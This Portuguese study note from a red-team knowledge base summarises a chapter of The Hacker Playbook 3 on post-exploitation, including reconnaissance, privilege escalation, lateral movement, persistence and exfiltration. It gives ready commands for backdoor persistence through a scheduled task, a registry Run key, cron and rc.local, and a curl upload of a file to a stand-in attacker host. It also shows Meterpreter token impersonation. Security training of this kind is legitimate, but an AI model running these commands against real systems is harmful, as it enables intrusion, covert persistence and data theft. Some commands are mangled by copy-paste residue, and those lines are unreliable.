---
tipo: referência
notion_id: 1c3b843c69aa81599876c1d6f0bd247a
fonte_url: https://app.notion.com/p/1c3b843c69aa81599876c1d6f0bd247a
titulo_original: 'Capítulo: The Red Zone'
caminho_original:
- GDS Defence
- Conteúdo
- 'Biblioteca '
- Biblioteca
- The Hacker Playbook 3
- Capítulos
tags_originais:
- Post Exploitation
ultima_edicao_origem: '2025-03-27T17:46:52.316Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/referencia
- origem/gds-defence
- estudo/capitulo
- tema/avaliacoes-e-escopo
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Biblioteca/Biblioteca/The Hacker Playbook 3/Capítulos/Capítulo The Red Zone 1c3b843c69aa81599876c1d6f0bd247a.md
cobertura_conteudo: completa
responsavel: gds_area_14
estado_pendencia: sem_pendencias_identificadas
pendencias: []
papel_estudo: capitulo
obra: The Hacker Playbook 3
capitulo: 7
ordem_leitura: 14
---
# 07 - The Red Zone

[[14 - Red Team e avaliação de segurança/Livros/The Hacker Playbook 3/00 - Índice - The Hacker Playbook 3|The Hacker Playbook 3]]  ·  [[14 - Red Team e avaliação de segurança/Livros/The Hacker Playbook 3/07 - Exercícios do capítulo 7|Prática]]  ·  [[14 - Red Team e avaliação de segurança/Livros/The Hacker Playbook 3/06 - The Onside Kick|← Anterior]]  ·  [[14 - Red Team e avaliação de segurança/Livros/The Hacker Playbook 3/08 - Special Teams|Próximo →]]

Tags: Post Exploitation
Capítulo: 7

# Capítulo 7: A Zona Vermelha - Pós-Explotação

### **Introdução**

Após comprometer com sucesso um sistema, a fase de **pós-explotação** se torna o foco principal. Nesta fase, você precisará determinar o que pode ser extraído do sistema comprometido, como pode se mover lateralmente para outros sistemas, como manter a persistência e como exfiltrar dados valiosos sem ser detectado.

A pós-explotação não é apenas sobre acessar um único sistema, mas sim sobre maximizar os privilégios e o controle na rede para garantir um acesso contínuo e obter o maior impacto possível. Este capítulo abordará técnicas para manter acesso, escalar privilégios, mover-se lateralmente, e exfiltrar dados de maneira furtiva.

Espaço para **diagrama de pós-explotação detalhando persistência, movimento lateral e exfiltração**.

---

### **Coleta de Informações do Sistema**

A primeira etapa após comprometer um sistema é coletar informações detalhadas sobre o ambiente, as quais permitirão entender melhor a infraestrutura, encontrar dados críticos e preparar o caminho para movimento lateral e persistência.

### **Coleta de Informações do Sistema Operacional**

Ferramentas como **systeminfo** (Windows) ou **uname** (Linux) podem fornecer informações detalhadas sobre o sistema comprometido, incluindo a versão do sistema operacional, o nome do host e as atualizações aplicadas.

Comando em Windows para coletar informações:

```powershell
systemin
```

Comando em Linux:

```bash
uname -a
```

Espaço para **captura de tela dos comandos systeminfo e uname coletando informações**.

---

### **Listagem de Usuários e Grupos**

É essencial identificar quais usuários estão presentes no sistema e a quais grupos eles pertencem. Isso ajuda a entender os níveis de acesso que você tem e quais contas podem ser mais úteis para escalar privilégios ou mover-se lateralmente.

Comando para listar usuários e grupos no Windows:

```powershell
Net user
net localgroup
```

Comando em Linux para listar usuários e grupos:

```bash
cat /etc/passwd
cat /etc/group
```

Espaço para **captura de tela da listagem de usuários e grupos em Windows e Linux**.

---

### **Escalação de Privilégios**

A **escalação de privilégios** é a etapa seguinte após a coleta de informações. Aqui, o objetivo é obter acesso mais elevado no sistema, seja se tornando administrador em um sistema Windows ou root em um sistema Linux. Abaixo estão algumas das técnicas comuns para escalar privilégios.

---

### **Escalação de Privilégios em Windows**

Uma técnica comum para escalar privilégios em Windows envolve explorar configurações incorretas de permissões ou vulnerabilidades no sistema. Uma das ferramentas mais populares para isso é o **Windows Exploit Suggester**, que sugere vulnerabilidades que podem ser exploradas no sistema comprometido com base nas informações do **systeminfo**.

Comando para usar o **Windows Exploit Suggester**:

```bash
python windows-exploit-suggester.py --database 2024-01-01.xlsx --systeminfo systeminfo.txt
```

Espaço para **imagem mostrando a execução do Windows Exploit Suggester**.

### **Escalação com Token Impersonation (Windows)**

Em ambientes Windows, o **token impersonation** pode ser utilizado para assumir os privilégios de outro usuário, permitindo que você execute ações com permissões elevadas. Ferramentas como **Incognito** no **Meterpreter** permitem explorar essa técnica.

Exemplo de comando com **Meterpreter** para listar e usar tokens:

```bash
meterpreter > use incognito
meterpreter > list_tokens -u
meterpreter > impersonate_token "NT AUTHORITY\SYSTEM"
```

Espaço para **captura de tela da técnica de token impersonation no Meterpreter**.

---

### **Escalação de Privilégios em Linux**

Em sistemas Linux, vulnerabilidades de escalada de privilégios geralmente estão relacionadas a permissões inadequadas ou a falhas no kernel. Ferramentas como **LinPEAS** podem ajudar a automatizar a busca por essas vulnerabilidades.

Comando para usar o **LinPEAS**:

```bash
./linpeas.sh
```

O LinPEAS examina o sistema e fornece uma lista de possíveis vetores de escalada de privilégios, como permissões incorretas em arquivos do **sudoers** ou programas **setuid** mal configurados.

Espaço para **captura de tela da execução do LinPEAS em um sistema Linux**.

---

### **Movimentação Lateral**

A movimentação lateral refere-se à capacidade de expandir o controle em toda a rede, movendo-se de um sistema comprometido para outro. Isso geralmente é feito explorando credenciais ou usando vulnerabilidades em sistemas vizinhos.

---

### **Movimentação Lateral em Ambientes Windows**

Em redes Windows, as técnicas de movimentação lateral mais comuns envolvem o uso de credenciais roubadas e a exploração de protocolos como **SMB** e **WMI** para executar comandos remotamente em outros sistemas.

Exemplo de movimentação lateral com **PsExec**:

```bash
psexec \\target_machine -u user -p password cmd
```

Exemplo de movimentação lateral com **WMI**:

```powershell
wmic /node:target_machine process call create "cmd.exe /c whoami"
```

Espaço para **imagem de um ataque de movimentação lateral usando PsExec ou WMI**.

---

### **Movimentação Lateral em Linux**

Em sistemas Linux, a movimentação lateral pode ser realizada através de **SSH**, **Rsync**, ou usando outras vulnerabilidades de rede. Se você tiver credenciais SSH, pode usá-las para se mover entre máquinas.

Exemplo de movimentação lateral com **SSH**:

```bash
bash
Copy code
ssh user@target_machine

```

Espaço para **captura de tela de um ataque de movimentação lateral com SSH**.

---

### **Persistência**

A **persistência** refere-se a garantir que você possa manter o acesso ao sistema comprometido, mesmo após reinicializações ou tentativas de remoção. Existem várias técnicas para configurar a persistência em sistemas Windows e Linux.

---

### **Persistência em Windows**

Uma das formas mais comuns de garantir persistência em Windows é configurar uma **tarefa agendada** ou usar o registro para iniciar um backdoor sempre que o sistema for reiniciado.

Comando para criar uma tarefa agendada que execute um script malicioso:

```powershell
powershell
Copy code
schtasks /create /sc onlogon /tn "Backdoor" /tr "C:\backdoor.exe"

```

Outra técnica envolve modificar o registro para garantir que o backdoor seja executado no login:

```bash
bash
Copy code
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Backdoor /t REG_SZ /d "C:\backdoor.exe"

```

Espaço para **captura de tela de criação de persistência no Windows com tarefas agendadas ou registro**.

---

### **Persistência em Linux**

Em sistemas Linux, a persistência pode ser configurada usando o cron para agendar a execução de scripts maliciosos ou modificando os arquivos de inicialização.

Exemplo de persistência usando o cron:

```bash
bash
Copy code
(crontab -l; echo "@reboot /path/to/backdoor.sh") | crontab -

```

Outra técnica comum é modificar o arquivo **/etc/rc.local** para garantir que o backdoor seja executado na inicialização:

```bash
bash
Copy code
echo "/path/to/backdoor.sh" >> /etc/rc.local

```

Espaço para **captura de tela de criação de persistência no Linux usando cron ou rc.local**.

---

### **Exfiltração de Dados**

Uma vez que você tenha comprometido o sistema e estabelecido persistência, o próximo passo é a exfiltração de dados valiosos. É crucial realizar essa etapa de forma furtiva para evitar detecção por soluções de monitoramento de rede.

---

### **Exfiltração via HTTP/HTTPS**

Uma das formas mais seguras de exfiltrar dados é através de **HTTP** ou **HTTPS**, usando POST requests para enviar os dados para um servidor remoto controlado pelo atacante.

Exemplo de exfiltração de dados usando **cURL**:

```bash
bash
Copy code
curl -X POST -d @file.txt http://malicious.com/upload

```

### **Exfiltração via DNS Tunneling**

Outra técnica avançada de exfiltração envolve o uso de **tunneling DNS**, onde os dados são encapsulados em consultas DNS e transmitidos para um servidor controlado pelo atacante.

Ferramenta comum para exfiltração via DNS Tunneling:

```bash
bash
Copy code
iodine -f -r target.com

```

Espaço para **diagrama de exfiltração de dados usando DNS tunneling**.

---

### **Conclusão**

A pós-explotação é a fase em que o Red Team realmente maximiza o impacto do ataque, movendo-se lateralmente pela rede, escalando privilégios e extraindo dados valiosos. Com o uso de técnicas eficazes de escalada de privilégios, persistência e exfiltração, é possível comprometer redes inteiras e manter o controle sobre elas de maneira furtiva e prolongada.

Espaço para **imagem final resumindo as etapas de pós-explotação
